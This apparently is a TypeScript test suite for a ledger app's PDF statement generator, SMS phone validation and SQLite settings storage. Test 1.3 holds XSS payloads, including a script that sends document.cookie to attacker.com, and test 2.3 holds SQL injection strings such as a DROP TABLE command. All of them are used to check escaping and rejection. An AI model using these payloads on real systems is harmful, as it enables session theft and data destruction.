import { describe, it, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import {
  buildStatementHtml,
  generatePartyStatementPdf,
  sharePartyStatementPdf,
  setMockPdfGenerator,
  setMockSharingFunction,
  resetMockPdfService,
  escapeHtml,
  formatAmount,
} from '../../apps/mobile/src/services/pdf-statement';
import {
  getSmsSettings,
  saveSmsSettings,
  validatePartyPhone,
  buildTransactionSmsUrl,
  dispatchTransactionSms,
  promptAndDispatchEntrySms,
  setMockSmsDispatcher,
  setMockPromptResolver,
  resetMockSmsService,
  DEFAULT_SMS_SETTINGS,
  SmsSettings,
} from '../../apps/mobile/src/services/sms';
import {
  buildEntrySmsMessage,
  filterReportEntries,
  calculateReportSummary,
  formatINR,
} from '../../packages/core/src';
import {
  getLocalDb,
  initDatabase,
  resetDbInstance,
  getPendingOutbox,
} from '../../apps/mobile/src/db/sqlite';
import { resetTestDb, getActiveTestDb } from '../adapters/sqlite-test-adapter';
import { setPlatformOS, resetPlatform, Linking } from '../adapters/react-native-test-adapter';
import {
  saveLocalCustomer,
  getLocalCustomerById,
  updateCustomerProfile,
} from '../../apps/mobile/src/db/local-queries';
import { generateUUID } from '../../apps/mobile/src/utils/uuid';
import type { Customer, LedgerEntry, SupplierLedgerEntry } from '../../packages/contracts/src';

describe('Milestone M11 Adversarial Challenger 2: PDF Generator, SMS Service & SQLite Persistence', () => {
  const businessId = '00000000-0000-0000-0000-000000000001';

  beforeEach(async () => {
    resetMockPdfService();
    resetMockSmsService();
    resetPlatform();
    resetDbInstance();
    const testDb = resetTestDb();
    await initDatabase(testDb as any);
  });

  afterEach(() => {
    resetMockPdfService();
    resetMockSmsService();
    resetPlatform();
  });

  // =========================================================================
  // SECTION 1: PDF STATEMENT GENERATOR ADVERSARIAL STRESS SUITE
  // =========================================================================
  describe('Challenge 1: PDF Statement Generator Adversarial Stress Suite', () => {
    it('1.1: generates valid statement HTML when transactions list is empty and metadata is missing', () => {
      const html = buildStatementHtml({
        party: {
          id: 'p-empty',
          name: 'Pooja',
          phone: null,
          partyType: 'CUSTOMER',
        },
        partyType: 'CUSTOMER',
        entries: [],
      });

      // Verification of basic structural integrity
      assert.ok(html.startsWith('<!DOCTYPE html>'));
      assert.ok(html.endsWith('</html>'));
      assert.match(html, /<title>Pooja Statement<\/title>/);
      assert.match(html, /<div class="party-name-title">Pooja Statement<\/div>/);
      assert.match(html, /Phone Number: N\/A/);

      // Business name fallback to TallyLake
      assert.match(html, /<div class="biz-brand">TallyLake<\/div>/);

      // Summary metrics when empty
      assert.match(html, /Opening Balance/);
      assert.match(html, /₹0\.00/);
      assert.match(html, /Total Debit\(-\)/);
      assert.match(html, /Total Credit\(\+\)/);
      assert.match(html, /Net Balance/);
      assert.match(html, /\(Settled up\)/);

      // Entries count line
      assert.match(html, /No\. of Entries: 0 \(All\)/);

      // Grand total row
      assert.match(html, /class="grand-total-row"/);
      assert.match(html, /Grand Total/);

      // Bottom footer banner
      assert.match(html, /class="bottom-banner"/);
      assert.match(html, /📞 Help: \+91-9606800800/);
    });

    it('1.2: handles 1,000 transactions at scale, filters out reversed entries, and calculates totals accurately', () => {
      const startTime = Date.now();
      const entries: LedgerEntry[] = [];
      let expectedDebit = 0;
      let expectedCredit = 0;

      // Generate 1,000 transactions
      for (let i = 0; i < 1000; i++) {
        const id = `tx-${i}`;
        const isReversed = i % 20 === 0; // 50 reversed entries (every 20th)
        const isOpening = i === 1; // 1 opening balance
        const isGave = i % 2 === 0; // Alternating Gave / Got
        const amountMinor = (i + 1) * 100; // Varying amounts

        if (!isReversed) {
          const isDebit = isOpening ? true : isGave;
          if (isDebit) {
            expectedDebit += amountMinor;
          } else {
            expectedCredit += amountMinor;
          }
        }

        entries.push({
          id,
          businessId,
          customerId: 'cust-scale-1000',
          entryType: isOpening ? 'OPENING_BALANCE' : isGave ? 'YOU_GAVE' : 'YOU_GOT',
          openingBalanceType: isOpening ? 'YOU_GAVE' : undefined,
          amountMinor,
          currency: 'INR',
          occurredAt: new Date(Date.UTC(2026, 10, (i % 28) + 1, 10, 0, 0)).toISOString(),
          dueDate: null,
          description: `Transaction Item #${i}`,
          paymentMethod: i % 3 === 0 ? 'UPI' : 'CASH',
          reference: `REF-${i}`,
          attachmentUri: null,
          status: isReversed ? 'REVERSED' : 'POSTED',
          reversalOfId: null,
          reversalReason: isReversed ? 'Cancelled entry' : null,
          createdByUserId: null,
          createdAt: new Date().toISOString(),
          updatedAt: new Date().toISOString(),
        });
      }

      const html = buildStatementHtml({
        businessName: 'High Volume Wholesalers',
        business: { name: 'High Volume Wholesalers', phone: '+91-9876543210' },
        party: {
          id: 'cust-scale-1000',
          name: 'Mega Retailer',
          phone: '+919988776655',
          partyType: 'CUSTOMER',
        },
        partyType: 'CUSTOMER',
        entries,
      });

      const elapsedMs = Date.now() - startTime;

      // Performance assertion: 1,000 entries should process within 250ms
      assert.ok(elapsedMs < 250, `Expected generation under 250ms, took ${elapsedMs}ms`);

      // 50 reversed entries must be excluded: exactly 950 table rows
      const rowMatches = html.match(/class="entry-row/g);
      assert.equal(rowMatches?.length, 950);

      // Verify no reversed description appears in table rows
      assert.equal(html.includes('>Transaction Item #0<'), false); // i=0 was reversed
      assert.equal(html.includes('>Transaction Item #20<'), false); // i=20 was reversed
      assert.equal(html.includes('>Transaction Item #1<'), true); // i=1 is active

      // Check alternating zebra striping
      const evenRows = html.match(/class="entry-row even"/g);
      assert.ok(evenRows && evenRows.length === 475);

      // Check grand totals in HTML match our exact sum
      const netExpected = expectedDebit - expectedCredit;
      assert.match(html, new RegExp(formatAmount(expectedDebit)));
      assert.match(html, new RegExp(formatAmount(expectedCredit)));
      assert.match(html, new RegExp(formatAmount(Math.abs(netExpected))));
    });

    it('1.3: neutralizes malicious HTML / XSS / Script / Iframe / SVG injection across all statement fields', () => {
      const maliciousParty = {
        id: 'cust-xss',
        name: '<script>alert("party-name")</script><img src=x onerror=steal()>',
        phone: '"><script>alert("party-phone")</script>',
        address: '<iframe src="https://evil.org"></iframe>',
        gstin: '29ABCDE1234F1Z5<b onmouseover=evil()>',
        partyType: 'CUSTOMER' as const,
      };

      const maliciousBusiness = {
        name: '"><svg onload=alert("biz-name")>SafeStore',
        phone: '+91-9606800800"><script>alert("biz-phone")</script>',
      };

      const maliciousEntries = [
        {
          id: 'e-xss-1',
          date: '2026-11-19T10:00:00Z',
          formattedDate: '19 Nov <script>alert("date")</script>',
          details: '<script>fetch("http://attacker.com/cookie="+document.cookie)</script>&"\'<>',
          paymentMethod: '<marquee onstart=alert("method")>CASH</marquee>',
          reference: '<a href="javascript:alert(\'ref\')">INV-999</a>',
          debitMinor: 50000,
          creditMinor: 0,
          runningBalanceMinor: 50000,
          balanceSuffix: 'Dr' as const,
        },
      ];

      const html = buildStatementHtml({
        businessName: maliciousBusiness.name,
        business: maliciousBusiness,
        party: maliciousParty,
        partyType: 'CUSTOMER',
        dateRangeLabel: '(<script>alert("date1")</script> - <script>alert("date2")</script>)',
        entries: maliciousEntries,
        summary: {
          filterLabel: '<b>Filter</b>',
          netBalanceStatusText: '<script>alert("status")</script>',
          generatedAtTimestamp: '10:00 AM <script>alert("time")</script>',
        },
      });

      // Strict security assertions: zero raw executable HTML tags
      assert.equal(html.includes('<script>'), false, 'Raw <script> tag detected!');
      assert.equal(html.includes('</script>'), false, 'Raw </script> tag detected!');
      assert.equal(html.includes('<img src=x'), false, 'Raw <img onerror> tag detected!');
      assert.equal(html.includes('<svg onload'), false, 'Raw <svg onload> tag detected!');
      assert.equal(html.includes('<iframe'), false, 'Raw <iframe> tag detected!');
      assert.equal(html.includes('<marquee'), false, 'Raw <marquee> tag detected!');
      assert.equal(
        html.includes('<a href="javascript:'),
        false,
        'Raw <a href="javascript:"> tag detected!'
      );
      assert.equal(
        html.includes('<b onmouseover='),
        false,
        'Raw tag with inline event handler detected!'
      );

      // Verify that characters were properly escaped to HTML entities
      assert.match(html, /&lt;script&gt;alert\(&quot;party-name&quot;\)&lt;\/script&gt;/);
      assert.match(html, /&lt;img src=x onerror=steal\(\)&gt;/);
      assert.match(html, /&lt;iframe src=&quot;https:\/\/evil\.org&quot;&gt;&lt;\/iframe&gt;/);
      assert.match(html, /&lt;svg onload=alert\(&quot;biz-name&quot;\)&gt;SafeStore/);
      assert.match(html, /&lt;b onmouseover=evil\(\)&gt;/);
      assert.match(html, /&amp;&quot;&#039;&lt;&gt;/);
    });

    it('1.4: handles missing / null / malformed fields gracefully without throwing or printing null/undefined', () => {
      // Test null phone
      const htmlNull = buildStatementHtml({
        party: {
          name: 'Suresh Kumar',
          phone: null,
          partyType: 'CUSTOMER',
        },
        partyType: 'CUSTOMER',
        entries: [],
      });
      assert.match(htmlNull, /Phone Number: N\/A/);

      // Test empty string phone
      const htmlEmpty = buildStatementHtml({
        party: {
          name: 'Suresh Kumar',
          phone: '',
          partyType: 'CUSTOMER',
        },
        partyType: 'CUSTOMER',
        entries: [],
      });
      assert.match(htmlEmpty, /Phone Number: N\/A/);

      // Test untrimmed whitespace phone: renders verbatim spaces
      const htmlWhitespace = buildStatementHtml({
        party: {
          name: 'Suresh Kumar',
          phone: '   ',
          partyType: 'CUSTOMER',
        },
        partyType: 'CUSTOMER',
        entries: [],
      });
      assert.match(htmlWhitespace, /Phone Number: {3}/);

      const html = buildStatementHtml({
        party: {
          name: 'Suresh Kumar',
          phone: null,
          address: undefined,
          gstin: undefined,
          partyType: 'CUSTOMER',
        },
        partyType: 'CUSTOMER',
        dateRangeLabel: undefined,
        business: {
          name: 'Supermart',
          phone: null, // null business phone
        },
        entries: [
          {
            id: 'e-sparse-1',
            date: 'not-a-valid-date',
            formattedDate: undefined,
            details: undefined,
            paymentMethod: null,
            reference: null,
            debitMinor: 0,
            creditMinor: 0,
            runningBalanceMinor: 0,
            balanceSuffix: '',
          },
        ],
      });

      // Party phone null should fallback to N/A
      assert.match(html, /Phone Number: N\/A/);

      // Business phone null should fallback to default
      assert.match(html, /Help: \+91-9606800800/);

      // Missing details should display placeholder "-"
      assert.match(html, /<div class="entry-details-main">-<\/div>/);

      // No literal "undefined" or "null" should be displayed to user
      assert.equal(html.includes('>undefined<'), false);
      assert.equal(html.includes('>null<'), false);
    });

    it('1.5: executes safely in headless environment when native expo-print and expo-sharing are absent', async () => {
      // 1. Generate statement in headless Node environment
      const uri = await generatePartyStatementPdf({
        party: { name: 'Adversarial Headless Test', partyType: 'CUSTOMER' },
        partyType: 'CUSTOMER',
        entries: [],
      });

      assert.ok(typeof uri === 'string');
      assert.ok(uri.startsWith('file:///simulated/statements/statement_'));
      assert.ok(uri.endsWith('.pdf'));

      // 2. Share statement in headless Node environment
      const shared = await sharePartyStatementPdf(uri, 'Test Statement');
      assert.equal(shared, true);

      // 3. Test on Platform web
      setPlatformOS('web');
      const webUri = await generatePartyStatementPdf({
        party: { name: 'Web Test', partyType: 'CUSTOMER' },
        partyType: 'CUSTOMER',
        entries: [],
      });
      assert.ok(webUri.startsWith('file:///simulated/statements/statement_'));

      const webShared = await sharePartyStatementPdf(webUri, 'Web Test');
      assert.equal(webShared, true);

      resetPlatform();

      // 4. Test mock failure propagation without unhandled rejection
      setMockPdfGenerator(async () => {
        throw new Error('Simulated printer hardware failure');
      });

      await assert.rejects(
        async () => {
          await generatePartyStatementPdf({
            party: { name: 'Error Test', partyType: 'CUSTOMER' },
            partyType: 'CUSTOMER',
            entries: [],
          });
        },
        {
          name: 'Error',
          message: 'Simulated printer hardware failure',
        }
      );

      // 5. Test mock sharing failure propagation
      setMockSharingFunction(async () => {
        throw new Error('Simulated sharing dialog cancelled or crashed');
      });

      await assert.rejects(
        async () => {
          await sharePartyStatementPdf('file:///test.pdf', 'Error Test');
        },
        {
          name: 'Error',
          message: 'Simulated sharing dialog cancelled or crashed',
        }
      );
    });
  });

  // =========================================================================
  // SECTION 2: SMS DISPATCH SERVICE & VALIDATION LOGIC SUITE
  // =========================================================================
  describe('Challenge 2: SMS Dispatch Service & Validation Logic Suite', () => {
    it('2.1: rejects missing, empty, or whitespace-only phone numbers and fails safely without dispatching', async () => {
      // Validation checks
      assert.deepEqual(validatePartyPhone(null), {
        valid: false,
        error: 'Mobile number is missing.',
      });
      assert.deepEqual(validatePartyPhone(undefined), {
        valid: false,
        error: 'Mobile number is missing.',
      });
      assert.deepEqual(validatePartyPhone(''), {
        valid: false,
        error: 'Mobile number is missing.',
      });
      assert.deepEqual(validatePartyPhone('    '), {
        valid: false,
        error: 'Mobile number is missing.',
      });

      // Dispatch checks
      let dispatched = false;
      setMockSmsDispatcher(async () => {
        dispatched = true;
        return { success: true };
      });

      const resEmpty = await dispatchTransactionSms({
        phone: '',
        message: 'Hello',
      });
      assert.equal(resEmpty.success, false);
      assert.equal(resEmpty.error, 'Mobile number is missing.');
      assert.equal(dispatched, false);

      // promptAndDispatchEntrySms check
      const resultPrompt = await promptAndDispatchEntrySms({
        customer: { id: 'c-nophone', name: 'No Phone Customer', phone: null, smsEnabled: true },
        entryType: 'YOU_GAVE',
        amountMinor: 50000,
        entryDate: '2026-11-19T10:00:00Z',
        totalBalanceMinor: 50000,
        businessName: 'TallyLake',
      });
      assert.equal(resultPrompt, false);
      assert.equal(dispatched, false);
    });

    it('2.2: rejects international non-Indian phone numbers per F21 & F45 specifications', async () => {
      const internationalNumbers = [
        { code: 'US', phone: '+1 202 555 0123' },
        { code: 'US raw', phone: '12025550123' },
        { code: 'UK', phone: '+44 7911 123456' },
        { code: 'UAE', phone: '+971 50 123 4567' },
        { code: 'Singapore', phone: '+65 9123 4567' },
        { code: 'Australia', phone: '+61 412 345 678' },
        { code: 'China', phone: '+86 138 0013 8000' },
      ];

      for (const item of internationalNumbers) {
        const val = validatePartyPhone(item.phone);
        assert.equal(
          val.valid,
          false,
          `Expected ${item.code} number ${item.phone} to be rejected.`
        );

        const dispatchRes = await dispatchTransactionSms({
          phone: item.phone,
          message: 'International test',
        });
        assert.equal(dispatchRes.success, false);
      }
    });

    it('2.3: rejects phone numbers with invalid characters, SQL injections, script tags, or non-mobile prefixes', async () => {
      const invalidInputs = [
        { desc: 'Alphanumeric', phone: '98765abcde' },
        { desc: 'Symbols', phone: '+91 98765$43210' },
        { desc: 'At sign', phone: '98765@43210' },
        { desc: 'SQL Injection', phone: "'+919876543210' OR '1'='1" },
        { desc: 'SQL Drop', phone: "'; DROP TABLE local_settings; --" },
        { desc: 'XSS script tag', phone: '<script>alert(1)</script>' },
        { desc: 'Too short (5 digits)', phone: '98765' },
        { desc: 'Too short (9 digits)', phone: '987654321' },
        { desc: 'Too long (15 digits)', phone: '987654321012345' },
        { desc: 'Starts with 0 (landline)', phone: '0112345678' },
        { desc: 'Starts with 1 (invalid)', phone: '1234567890' },
        { desc: 'Starts with 2 (invalid)', phone: '2345678901' },
        { desc: 'Starts with 3 (invalid)', phone: '3456789012' },
        { desc: 'Starts with 4 (invalid)', phone: '4567890123' },
        { desc: 'Starts with 5 (invalid)', phone: '5678901234' },
      ];

      for (const item of invalidInputs) {
        const val = validatePartyPhone(item.phone);
        assert.equal(val.valid, false, `Expected ${item.desc} (${item.phone}) to be rejected.`);

        const res = await dispatchTransactionSms({ phone: item.phone, message: 'Test' });
        assert.equal(res.success, false);
      }
    });

    it('2.4: accepts and normalizes all valid Indian mobile formats starting with 6, 7, 8, 9', () => {
      const validCases = [
        { raw: '9876543210', expected: '+919876543210' },
        { raw: '+919876543210', expected: '+919876543210' },
        { raw: '919876543210', expected: '+919876543210' },
        { raw: '09876543210', expected: '+919876543210' },
        { raw: '98765 43210', expected: '+919876543210' },
        { raw: '+91 98765 43210', expected: '+919876543210' },
        { raw: '98765-43210', expected: '+919876543210' },
        { raw: '+91-98765-43210', expected: '+919876543210' },
        { raw: '(098) 7654-3210', expected: '+919876543210' },
        { raw: '6123456789', expected: '+916123456789' }, // Starts with 6
        { raw: '7123456789', expected: '+917123456789' }, // Starts with 7
        { raw: '8123456789', expected: '+918123456789' }, // Starts with 8
        { raw: '9123456789', expected: '+919123456789' }, // Starts with 9
      ];

      for (const c of validCases) {
        const val = validatePartyPhone(c.raw);
        assert.equal(val.valid, true, `Expected valid: ${c.raw}`);
        assert.equal(val.normalized, c.expected);
      }
    });

    it('2.5: constructs correct sms: URI scheme with full body URL-encoding across Unicode scripts and special characters', () => {
      const message =
        'नमस्ते Priya! ₹1,500.50 added. Total due: ₹3,200. Check: https://tallylake.com/t/priya?ref=1&src=sms#details\nThank you!';
      const phone = '+91 98765-43210';
      const url = buildTransactionSmsUrl(phone, message, 1);

      assert.ok(url.startsWith('sms:+919876543210?body='));
      // Verify body is properly encoded
      assert.ok(!url.includes(' ')); // Spaces must be %20
      assert.ok(!url.includes('\n')); // Newlines must be encoded
      assert.ok(url.includes('%E0%A4%A8%E0%A4%AE%E0%A4%B8%E0%A5%8D%E0%A4%A4%E0%A5%87')); // नमस्ते in UTF-8 hex
    });
  });

  // =========================================================================
  // SECTION 3: SQLITE local_settings PERSISTENCE, CONCURRENCY & RESET STATES
  // =========================================================================
  describe('Challenge 3: SQLite local_settings Persistence, Concurrency & Reset States', () => {
    it('3.1: survives 100 concurrent asynchronous reads, writes, and toggles without DB locking or corruption', async () => {
      const db = await getLocalDb();

      // Fire 100 parallel async operations
      const promises: Promise<any>[] = [];

      for (let i = 0; i < 100; i++) {
        if (i % 3 === 0) {
          // Write SIM slot 1 & Hindi
          promises.push(
            saveSmsSettings(
              {
                preferredSimSlot: 1,
                defaultLanguage: 'Hindi',
                globalFreeSmsEnabled: true,
              },
              db
            )
          );
        } else if (i % 3 === 1) {
          // Write SIM slot 2 & Telugu
          promises.push(
            saveSmsSettings(
              {
                preferredSimSlot: 2,
                defaultLanguage: 'Telugu',
                globalFreeSmsEnabled: i % 2 === 0,
              },
              db
            )
          );
        } else {
          // Concurrent read
          promises.push(getSmsSettings(db));
        }
      }

      const results = await Promise.all(promises);
      assert.equal(results.length, 100);

      // Verify DB is healthy and returns valid settings afterwards
      const finalSettings = await getSmsSettings(db);
      assert.ok(finalSettings.preferredSimSlot === 1 || finalSettings.preferredSimSlot === 2);
      assert.ok(['Hindi', 'Telugu'].includes(finalSettings.defaultLanguage));
      assert.equal(typeof finalSettings.globalFreeSmsEnabled, 'boolean');
    });

    it('3.2: recovers gracefully from corrupted, malformed JSON and unexpected string values in local_settings', async () => {
      const db = await getLocalDb();

      // Inject adversarial and malformed values directly into SQLite local_settings table
      const corruptEntries: [string, string][] = [
        ['sms_preferred_sim_slot', '{"invalid_json": [1, 2'], // truncated JSON
        ['sms_global_free_enabled', 'not_a_boolean_garbage_value'], // unexpected string
        ['sms_default_language', ''], // empty string
        ['sms_auto_prompt_enabled', '{"foo": "bar"}'], // object json string
        ['sms_sim1_carrier', ''], // empty carrier
      ];

      for (const [key, val] of corruptEntries) {
        await db.runAsync(
          `INSERT INTO local_settings (key, value) VALUES (?, ?) ON CONFLICT(key) DO UPDATE SET value = excluded.value`,
          [key, val]
        );
      }

      // getSmsSettings must not throw syntax or type errors
      const safe = await getSmsSettings(db);

      // preferredSimSlot must safely default to 1 (only exact '2' yields 2)
      assert.equal(safe.preferredSimSlot, 1);

      // globalFreeSmsEnabled only becomes false if string is exactly 'false'
      assert.equal(safe.globalFreeSmsEnabled, true);

      // autoPromptEnabled only becomes false if string is exactly 'false'
      assert.equal(safe.autoPromptEnabled, true);

      // defaultLanguage falls back to DEFAULT_SMS_SETTINGS.defaultLanguage
      assert.equal(safe.defaultLanguage, 'English');

      // sim1Carrier falls back to DEFAULT_SMS_SETTINGS.sim1Carrier
      assert.equal(safe.sim1Carrier, DEFAULT_SMS_SETTINGS.sim1Carrier);

      // Test with preferredSimSlot = '99' or 'null'
      await db.runAsync(
        `INSERT INTO local_settings (key, value) VALUES ('sms_preferred_sim_slot', '99') ON CONFLICT(key) DO UPDATE SET value = excluded.value`
      );
      const slot99 = await getSmsSettings(db);
      assert.equal(slot99.preferredSimSlot, 1);

      await db.runAsync(
        `INSERT INTO local_settings (key, value) VALUES ('sms_preferred_sim_slot', 'null') ON CONFLICT(key) DO UPDATE SET value = excluded.value`
      );
      const slotNull = await getSmsSettings(db);
      assert.equal(slotNull.preferredSimSlot, 1);
    });

    it('3.3: returns 100% exact DEFAULT_SMS_SETTINGS on clean wipe / reset state and supports partial updates', async () => {
      const db = await getLocalDb();

      // 1. Wipe all local_settings
      await db.runAsync(`DELETE FROM local_settings;`);

      // 2. Fetch settings on empty DB
      const fresh = await getSmsSettings(db);
      assert.deepEqual(fresh, DEFAULT_SMS_SETTINGS);

      // 3. Partial update: only update preferredSimSlot to 2
      await saveSmsSettings({ preferredSimSlot: 2 }, db);

      const afterSlot = await getSmsSettings(db);
      assert.equal(afterSlot.preferredSimSlot, 2);
      // All other settings must remain intact at defaults
      assert.equal(afterSlot.globalFreeSmsEnabled, DEFAULT_SMS_SETTINGS.globalFreeSmsEnabled);
      assert.equal(afterSlot.defaultLanguage, DEFAULT_SMS_SETTINGS.defaultLanguage);
      assert.equal(afterSlot.autoPromptEnabled, DEFAULT_SMS_SETTINGS.autoPromptEnabled);
      assert.equal(afterSlot.sim1Carrier, DEFAULT_SMS_SETTINGS.sim1Carrier);
      assert.equal(afterSlot.sim2Carrier, DEFAULT_SMS_SETTINGS.sim2Carrier);

      // 4. Partial update: only update defaultLanguage to Hinglish
      await saveSmsSettings({ defaultLanguage: 'Hinglish' }, db);

      const afterLang = await getSmsSettings(db);
      assert.equal(afterLang.preferredSimSlot, 2); // Sim slot 2 preserved!
      assert.equal(afterLang.defaultLanguage, 'Hinglish');
    });
  });

  // =========================================================================
  // SECTION 4: INTEGRATION, CUSTOMER PREFERENCES & OUTBOX SYNCHRONIZATION
  // =========================================================================
  describe('Challenge 4: Integration, Customer Preferences & Outbox Synchronization', () => {
    it('4.1: respects customer smsEnabled preference and global toggle gating', async () => {
      const db = await getLocalDb();
      let dispatched = false;
      setMockSmsDispatcher(async () => {
        dispatched = true;
        return { success: true };
      });
      setMockPromptResolver(async () => true);

      // Case A: Customer has smsEnabled = false
      const resA = await promptAndDispatchEntrySms({
        customer: { id: 'c-optout', name: 'Opt Out', phone: '+919876543210', smsEnabled: false },
        entryType: 'YOU_GAVE',
        amountMinor: 20000,
        entryDate: '2026-11-19T10:00:00Z',
        totalBalanceMinor: 20000,
        businessName: 'TallyLake',
        db,
      });
      assert.equal(resA, false);
      assert.equal(dispatched, false);

      // Case B: Globally disabled in local_settings
      await saveSmsSettings({ globalFreeSmsEnabled: false }, db);

      const resB = await promptAndDispatchEntrySms({
        customer: { id: 'c-active', name: 'Active Cust', phone: '+919876543210', smsEnabled: true },
        entryType: 'YOU_GAVE',
        amountMinor: 20000,
        entryDate: '2026-11-19T10:00:00Z',
        totalBalanceMinor: 20000,
        businessName: 'TallyLake',
        db,
      });
      assert.equal(resB, false);
      assert.equal(dispatched, false);

      // Case C: Both enabled and user approves
      await saveSmsSettings({ globalFreeSmsEnabled: true }, db);

      const resC = await promptAndDispatchEntrySms({
        customer: { id: 'c-active', name: 'Active Cust', phone: '+919876543210', smsEnabled: true },
        entryType: 'YOU_GAVE',
        amountMinor: 20000,
        entryDate: '2026-11-19T10:00:00Z',
        totalBalanceMinor: 20000,
        businessName: 'TallyLake',
        db,
      });
      assert.equal(resC, true);
      assert.equal(dispatched, true);
    });

    it('4.2: mutates customer SMS preferences in SQLite and enqueues UPDATE mutation in sync_outbox', async () => {
      const db = await getLocalDb();
      const customerId = generateUUID();

      const customer: Customer = {
        id: customerId,
        businessId,
        name: 'Anita Roy',
        phone: '9876543210',
        address: null,
        email: null,
        notes: null,
        parentCustomerId: null,
        openingBalanceType: 'YOU_GAVE',
        buildingNumber: null,
        areaLocality: null,
        pincode: null,
        city: null,
        state: null,
        shippingSameAsBilling: true,
        shippingAddress: null,
        gstin: null,
        photoUri: null,
        smsLanguage: 'English',
        smsEnabled: true,
        isArchived: false,
        createdAt: new Date().toISOString(),
        updatedAt: new Date().toISOString(),
      };

      await saveLocalCustomer(db, customer);

      // Update customer SMS settings
      await updateCustomerProfile(db, customerId, {
        smsEnabled: false,
        smsLanguage: 'Telugu',
      });

      // Verify SQLite row updated
      const fetched = await getLocalCustomerById(db, customerId);
      assert.equal(fetched?.smsEnabled, false);
      assert.equal(fetched?.smsLanguage, 'Telugu');

      // Verify sync_outbox contains CUSTOMER UPDATE mutation
      const pendingOutbox = await getPendingOutbox();
      const customerUpdate = pendingOutbox.find(
        (m) =>
          m.entity_id === customerId && m.operation === 'UPDATE' && m.entity_type === 'CUSTOMER'
      );
      assert.ok(customerUpdate, 'Expected CUSTOMER UPDATE mutation in sync_outbox');
      const payload = JSON.parse(customerUpdate.payload);
      assert.equal(payload.smsEnabled, false);
      assert.equal(payload.smsLanguage, 'Telugu');
    });

    it('4.3: generates correct entry SMS templates across all 4 languages with boundary amounts and invalid dates', () => {
      const edgeDate = 'invalid-iso-date';
      const edgeParty = '🚨 Sri Balaji & Sons (Wholesale) 🌟';

      // English
      const en = buildEntrySmsMessage({
        partyName: edgeParty,
        amountMinor: 0, // 0 rupees
        entryType: 'YOU_GAVE',
        entryDate: edgeDate,
        totalBalanceMinor: -50000, // Negative balance (You will give)
        businessName: 'Sri Krishna Foods',
        language: 'English',
      });
      assert.match(en, /Hi\. Entry added for Rs -0 on/);
      assert.match(en, /Total dues : Rs -500/);
      assert.match(en, /Check history: https:\/\/tallylake\.com\/t\//);
      assert.match(en, /Sri Krishna Foods/);

      // Hindi
      const hi = buildEntrySmsMessage({
        partyName: 'Rahul',
        amountMinor: 100000000, // ₹10,00,000 (crore level)
        entryType: 'YOU_GOT',
        entryDate: '2026-11-19T10:00:00Z',
        totalBalanceMinor: 100000000,
        businessName: 'Sri Krishna Foods',
        language: 'Hindi',
      });
      assert.match(hi, /नमस्ते\. 19 Nov को रु \+1000000 की प्रविष्टि जोड़ी गई/);
      assert.match(hi, /कुल बकाया : रु \+1000000/);

      // Hinglish
      const hinglish = buildEntrySmsMessage({
        partyName: 'Mohan',
        amountMinor: 25000,
        entryType: 'YOU_GAVE',
        entryDate: '2026-11-19T10:00:00Z',
        totalBalanceMinor: 25000,
        businessName: 'Sri Krishna Foods',
        language: 'Hinglish',
      });
      assert.match(hinglish, /Hi\. 19 Nov ko Rs -250 ki entry add hui/);
      assert.match(hinglish, /Total dues : Rs \+250/);

      // Telugu
      const te = buildEntrySmsMessage({
        partyName: 'Venkatesh',
        amountMinor: 75000,
        entryType: 'YOU_GOT',
        entryDate: '2026-11-19T10:00:00Z',
        totalBalanceMinor: 0,
        businessName: 'Sri Krishna Foods',
        language: 'Telugu',
      });
      assert.match(te, /హాయ్, 19 Novన రూ\. \+750కి ఎంట్రీ చేయబడింది\./);
      assert.match(te, /పూర్తి బాకీ: రూ\. \+0\./);
    });
  });
});
